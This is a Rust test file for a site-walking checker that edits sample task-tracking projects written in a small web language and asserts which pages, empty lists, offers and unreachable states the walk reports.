    assert_eq!((&report["kinds"], &report["not_shown"]), (&json!(1), &json!(["Old, for which the view gives everybody an Error"])));
    // A list that is there only with a record leads a new person nowhere.
    let dir = service();
    let root = &dir.path().join("shop");
    let new = [("src/site.aivl", "after |> task.list desk Ok", "after |> task.list listed"), ("src/site.aivl", "desk page task.Listed =", "listed page task.Listed = case page.items\n  [] -> Error(Nil)\n  _ -> page |> desk Ok\ndesk page task.Listed =")];
    finds(&changed(root, &new, &[]), "Y014", &["/ leads to /desk/, and a member gets no page there, as long as nobody has added a record, because"]);
}

/// Nobody types a word when a form goes out as it stands.
#[test]
fn a_search_gets_a_word_that_something_has_and_one_that_nothing_has() {
    let view = "  Home -> frame(\"Home\", html.p(html.a(Search(\"\"), \"Search\")))\n  Search(words) -> \"Towns\", [html.form(Search(words), searching), html.ul(map(filter([\"Lima\", \"Cusco\"], fits(words)), item))] |> frame\nfits name words = words == \"\" || name == words\nitem name = html.li(name)\nsearching words = [ui.input(words, \"Town\", []), html.submit(\"Look\")]\n";
    let dir = site("Page = Home | Search(words String)\n", view, &["Home.path=/", "Search.path=/search/", "Search.state=words \"\""]);
    let report = walked(dir.path(), &[]);
    finds(&report, "Y008", &["html.ul is empty"]);
    let pages = report["findings"][0]["pages"].as_array().unwrap();
    assert_eq!((&report["pages"], pages), (&json!(4), &vec![json!("/search/?words=qxzzyv")]), "{report:#}");
}

/// What the walk of one person, of one world or of one kind knows, the others need too.
#[test]
fn every_page_that_somebody_can_open_is_shown() {
    let dir = service();
    let root = &dir.path().join("shop");
    let (site, empty) = ("src/site.aivl", "html.ul([])");
    let status = "html.p(stated(found.value.status))";
    let done = (site, status, "listed(found.value.status)");
    let listed = (site, "stated status = case status\n  Open -> \"It is open.\"\n  Done -> \"It is done.\"\n", "listed status = case status\n  Open -> html.p(\"It is open.\")\n  Done -> html.ul([])\n");
    // No link leads to a finished task, and to an open one it does.
    let row = (site, "row found task.Found = html.li(html.a(One(found.key), found.value.title))", "row found task.Found = case found.value.status\n  Open -> html.li(html.a(One(found.key), found.value.title))\n  Done -> html.li(found.value.title)");
    finds(&changed(root, &[done, listed, row], &[]), "Y008", &["html.ul is empty"]);

    // A calendar without an end, in the world without records too.
    fs::write(root.join("src/sitemap.aivl"), "Page = Home | Desk(after Result(String, Nil)) | One(key task.Key) | Week(number Int)\n").unwrap();
    projects::fill(root, "pages/sitemap", &["Week.path=/weeks/{number}/"]);
    let old = fs::read_to_string(root.join(site)).unwrap();
    let rows = old.replace("html.p(html.a(Desk(Error(Nil)), \"Your tasks\"))))", "[html.p(html.a(Desk(Error(Nil)), \"Your tasks\")), html.p(html.a(Week(1), \"Weeks\"))]))").replace("  One(key) ->", "  Week(number) -> Ok(frame(f\"Week $number:d\", html.p(html.a(Week(number + 1), \"The next one\"))))\n  One(key) ->");
    fs::write(root.join(site), &rows).unwrap();
    let report = changed(root, &[done, listed], &["--limit", "100"]);
    finds(&report, "Y008", &["html.ul is empty"]);
    let left = report["not_shown"].as_array().unwrap();
    assert!(left.len() == 1 && left[0].as_str().unwrap().contains("of Week past the limit of 100"), "{report:#}");

    // Only the owner reads the notes, and has the link. A member can get its address.
    let week = rows.replace("html.p(html.a(Week(1), \"Weeks\"))", "html.p(\"Hello\")").replace("Week(number) -> Ok(frame(f\"Week $number:d\", html.p(html.a(Week(number + 1), \"The next one\"))))", "Week(number) -> Error(Nil) |> task.list week(_, number) Ok");
    let week = week.replace("html.p(noted(found.value.notes))", "noted(found.value.notes)").replace("  Ok(text) -> \"Notes: \" <> text\n  Error(Nil) -> \"The notes are for the owner.\"", "  Ok(_) -> html.p(html.a(Week(1), \"The first week\"))\n  Error(Nil) -> html.p(\"The notes are for the owner.\")");
    fs::write(root.join(site), format!("{week}week page task.Listed number = frame(f\"Week $number:d\", [notes(page.items)])\nnotes items = case items\n  [] -> html.p(\"Nothing yet.\")\n  [first, .._] -> only(first)\nonly found task.Found = case found.value.notes\n  Ok(_) -> html.p(\"The notes of the week.\")\n  Error(Nil) -> {empty}\n")).unwrap();
    let report = walked(root, &[]);
    finds(&report, "Y008", &["html.ul is empty"]);
    assert_eq!(report["findings"][0]["pages"], json!(["/weeks/1/"]), "{report:#}");
}

/// A number that only the view compares, an alternative together with a number, the time of the
/// clock, the last field of a large type, and three fields that change together.
#[test]
fn records_reach_what_the_view_tells_apart() {
    let dir = service();
    let root = &dir.path().join("shop");
    let (site, domain) = ("src/site.aivl", "src/domain.aivl");
    let one = "html.p(stated(found.value.status))";
    let gone = (site, "stated status = case status\n  Open -> \"It is open.\"\n  Done -> \"It is done.\"\n", "");
    let shown = |parts: &str| parts.replace("EMPTY", "html.ul([])").replace("FINE", "html.p(\"Fine.\")");
    let both = shown("both(found.value.status, found.value.effort)");
    let rows = shown("both status effort =\n  status == Done && effort > 41 -> EMPTY\n  _ -> FINE\n");
    finds(&changed(root, &[gone, (site, one, &both), (site, "noted notes =", &format!("{rows}noted notes ="))], &[]), "Y008", &[]);

    let rule = ("src/task.aivl", "next.title == \"\" ||", "next.title == \"\" || (next.place == \"\") != (next.day == 0) || (next.day == 0) != (next.price == 0) ||");
    let wide = "a1 String, a2 String, a3 String, a4 String, a5 String, a6 Int, a7 Int, notes String, place String, day Int, price Int, due Int)";
    let text = fs::read_to_string(root.join(domain)).unwrap();
    fs::write(root.join(domain), text.replace("notes String)", wide)).unwrap();
    let edits = [rule, gone];
    projects::fill(root, "access/task", &["a1=member", "a2=member", "a3=member", "a4=member", "a5=member", "a6=member", "a7=member", "place=member", "day=member", "price=member", "due=member"]);
    // Every task begins without a plan.
    let planned = shown("planned(found.value.place)");
    let rows = shown("planned place = case place\n  \"\" -> EMPTY\n  _ -> FINE\nnoted notes =");
    finds(&changed(root, &[&edits[..], &[(site, one, &planned), (site, "noted notes =", &rows)]].concat(), &[]), "Y008", &[]);
    projects::fill(root, "modules/site", &["grants=Abort,Clock,Read<task>", "imports+=aiv/clock"]);
    let late = [(site, "view!Abort,Read<task> page", "view!Abort,Clock,Read<task> page"), (site, "found |> one Ok", "found |> one(_, clock.now()) Ok"), (site, "one found task.Found =", "one found task.Found now ="), (site, one, "late(found.value.due, now)")];
    let rows = shown("late due now =\n  due > now -> EMPTY\n  _ -> FINE\nnoted notes =");
    finds(&changed(root, &[&edits[..], &late, &[(site, "noted notes =", &rows)]].concat(), &[]), "Y008", &[]);
}

/// What a page offers is a change of one record, and not the name of an act.
#[test]
fn an_offer_is_what_it_would_change() {
    // Each of the two acts does what the other one could, and no rule can tell them apart.
    let two = "finish key status = case status\n  Open -> html.button(Finish(key, status: Done), \"Finish\")\n  Done -> html.button(Reopen(key, status: Open), \"Reopen\")\n";
    let dir = acting("Finish(key task.Key, status Status) | Reopen(key task.Key, status Status)", &format!("offer key status _ = finish(key, status)\n{two}"));
    let root = &dir.path().join("shop");
    projects::fill(root, "acts/asks", &["Reopen.does=task.change"]);
    let rule = ("src/task.aivl", "Ok(old) -> old.status == Open && next == Task(..old, status: Done)", "Ok(old) -> next == Task(..old, status: next.status)");
    let done = ("src/site.aivl", "done _ _ _ = html.done(Desk(Error(Nil)), \"Done.\")", "done act _ _ = case act\n  Finish(..) -> html.done(Desk(Error(Nil)), \"Done.\")\n  Reopen(..) -> html.done(Desk(Error(Nil)), \"Open again.\")");
    let report = changed(root, &[rule, done], &[]);
    assert_eq!((&report["ok"], &report["complete"]), (&json!(true), &json!(true)), "{report:#}");

    // The same act with another value is another offer.
    let three = "finish key status = case status\n  Open -> html.button(Finish(key, status: Dropped), \"Drop\")\n  _ -> html.p(\"This is over.\")\n";
    let dir = acting(FINISH, &format!("offer key status _ = finish(key, status)\n{three}"));
    let rule = ("src/task.aivl", "next == Task(..old, status: Done)", "next.status != Open");
    let gone = ("src/site.aivl", "  Done -> \"It is done.\"", "  Done -> \"It is done.\"\n  Dropped -> \"It is gone.\"");
    let report = changed(&dir.path().join("shop"), &[("src/domain.aivl", "Open | Done", "Open | Done | Dropped"), rule, gone], &[]);
    finds(&report, "Y018", &["No page offers the owner Finish with status Done for a record that /desk/r"]);

    // A form for a new record that is there only while the list is empty.
    let dir = acting(FINISH, &format!("offer key status _ = finish(key, status)\n{FINISHING}"));
    let root = &dir.path().join("shop");
    projects::fill(root, "web/tasks", &["owned=100"]);
    fs::write(root.join("src/asks.aivl"), format!("Act = {FINISH} | Add(title String, effort Int, status Status, notes String)\n")).unwrap();
    projects::fill(root, "acts/asks", &["Add.does=task.create"]);
    let edits = [
        ("src/site.aivl", "html.p(noted(found.value.notes))", "html.p(\"Notes: \" <> found.value.notes)"),
        ("src/site.aivl", "[rows(page.items), more(page.next)]", "[rows(page.items), more(page.next), adds(page.items)]"),
        ("src/site.aivl", "done _ _ _ = html.done(Desk(Error(Nil)), \"Done.\")", "adds items = case items\n  [] -> html.form(Add(title: _, effort: _, status: Open, notes: \"-\"), adding)\n  _ -> html.p(\"One at a time.\")\nadding title effort _ _ = [ui.input(title, \"Title\", []), ui.number(effort, \"Hours\", []), html.submit(\"Add\")]\ndone act _ _ = case act\n  Finish(..) -> html.done(Desk(Error(Nil)), \"Done.\")\n  Add(..) -> html.done(Desk(Error(Nil)), \"Added.\")"),
    ];
    finds(&changed(root, &edits, &[]), "Y018", &["No page offers the owner Add. The service does it for the owner who asks."]);
}

/// The rule can ask more of the other fields than a plain value.
#[test]
fn a_choice_is_asked_with_the_values_of_a_real_record() {
    let form = "offer key status effort = case status\n  Open -> html.form(Move(key, status: Open, effort:), moving)\n  Done -> html.p(\"This is done.\")\nmoving _ status effort = [ui.select(status, \"Status\", [html.option(Open, \"Open\")], []), ui.number(effort, \"Hours\", []), html.submit(\"Move\")]\n";
    let dir = acting("Move(key task.Key, status Status, effort Int)", form);
    let root = &dir.path().join("shop");
    let rule = |text: &str| ("src/task.aivl".to_owned(), "Ok(old) -> old.status == Open && next == Task(..old, status: Done)".to_owned(), text.to_owned());
    let (file, from, to) = rule("Ok(old) -> old.status == Open && next.effort == 77");
    finds(&changed(root, &[(&file, &from, &to)], &[]), "Y018", &["does not show Done, and the service takes it from the owner"]);
    // The service takes nothing at all here, so nobody knows about the choice.
    let (file, from, to) = rule("Ok(old) -> old.status == Open && next.title != old.title");
    let report = changed(root, &[(&file, &from, &to)], &[]);
    assert_eq!((&report["ok"], &report["complete"], &report["not_shown"]), (&json!(true), &json!(false), &json!(["a change by Move that the service stores", "whether the service takes Done for status of Move, which no control shows"])), "{report:#}");
}

/// The walk names what no accepted record has, and a rule that accepts nothing.
#[test]
fn what_no_record_has_is_not_shown() {
    let dir = service();
    let root = &dir.path().join("shop");
    let rule = root.join("src/task.aivl");
    let old = fs::read_to_string(&rule).unwrap();
    let (_, rest) = old.split_once("\n\n").unwrap();
    fs::write(&rule, format!("main _ next Task _ =\n  next.title == \"\" -> Reject(\"empty\")\n  next.status == Done -> Reject(\"never\")\n  _ -> Commit\n\n{rest}")).unwrap();
    let report = walked(root, &[]);
    assert_eq!((&report["ok"], &report["complete"], &report["not_shown"]), (&json!(true), &json!(false), &json!(["found no record with status Done"])), "{report:#}");
    fs::write(&rule, format!("main _ next Task _ =\n  next.title == \"a\" && next.title == \"b\" -> Commit\n  _ -> Reject(\"never\")\n\n{rest}")).unwrap();
    let report = walked(root, &[]);
    assert_eq!(report["complete"], false);
    assert_eq!(report["not_shown"][0], "One, to which no page leads", "{report:#}");
    assert_eq!(report["not_shown"][1], "no record at all, because the rule of the service accepted none");
}

#[test]
fn a_project_without_a_site_has_no_walk() {
    let dir = projects::example("hello");
    let (good, text) = asked(dir.path(), &["walk"]);
    assert!(!good && text.starts_with("Y010 · This project has no site"), "{text}");
}

/// A check gets 60 pages of a kind for each person. Here only the last records can be done, and only
/// the page of one that is done has a finding. One record of each state comes first, so the check has
/// it all the same, and it says how many pages it has not judged. That changes nothing in a walk.
#[test]
fn a_check_has_a_page_of_each_state_among_the_first() {
    let dir = projects::example("desk");
    let root = dir.path();
    projects::edit(root, "src/task.aivl", "  !allowed -> Reject", "  next.status == Done && next.effort != 997 -> Reject(\"bad_transition\")\n  !allowed -> Reject");
    let many: String = (100..180).map(|n| format!("  {n} -> \"{n} hours\"\n")).collect();
    projects::edit(root, "src/site.aivl", "[noted(found.value.notes), ..open(found)] |> frame\n", &format!("[html.p(hours(found.value.effort)), noted(found.value.notes), ..open(found)] |> frame\n\nhours effort = case effort\n{many}  _ -> \"Some hours\"\n"));
    projects::edit(root, "src/site.aivl", "  Done -> [html.p(\"This task is done, so nobody can change it.\")]", "  Done -> [html.p(\"This task is done, so nobody can change it.\"), html.ul([])]");
    let empty = |all: &Value| all.as_array().unwrap().iter().filter(|one| one["code"] == "Y008").count();
    let out = Command::new(projects::KIT).args(["check", "--json"]).current_dir(root).output().unwrap();
    let info: Value = serde_json::from_slice(&out.stdout).unwrap();
    let judged = &info["judged"];
    assert!(!out.status.success() && empty(&judged["findings"]) == 1, "{info:#}");
    let partly = &judged["partly_judged"][0];
    assert!(partly["page"] == "One" && partly["judged"] == 60 && partly["known"].as_u64().unwrap() > 90, "{info:#}");
    let (_, text) = asked(root, &["check"]);
    assert!(text.contains(&format!("\nOne · Judged 60 of the {} pages that the check knows. aivk walk judges up to 1000 for each person.\n", partly["known"])), "{text}");
    assert_eq!(empty(&walked(root, &["--limit", "60"])["findings"]), 0);
    assert_eq!(empty(&walked(root, &[])["findings"]), 1);
}
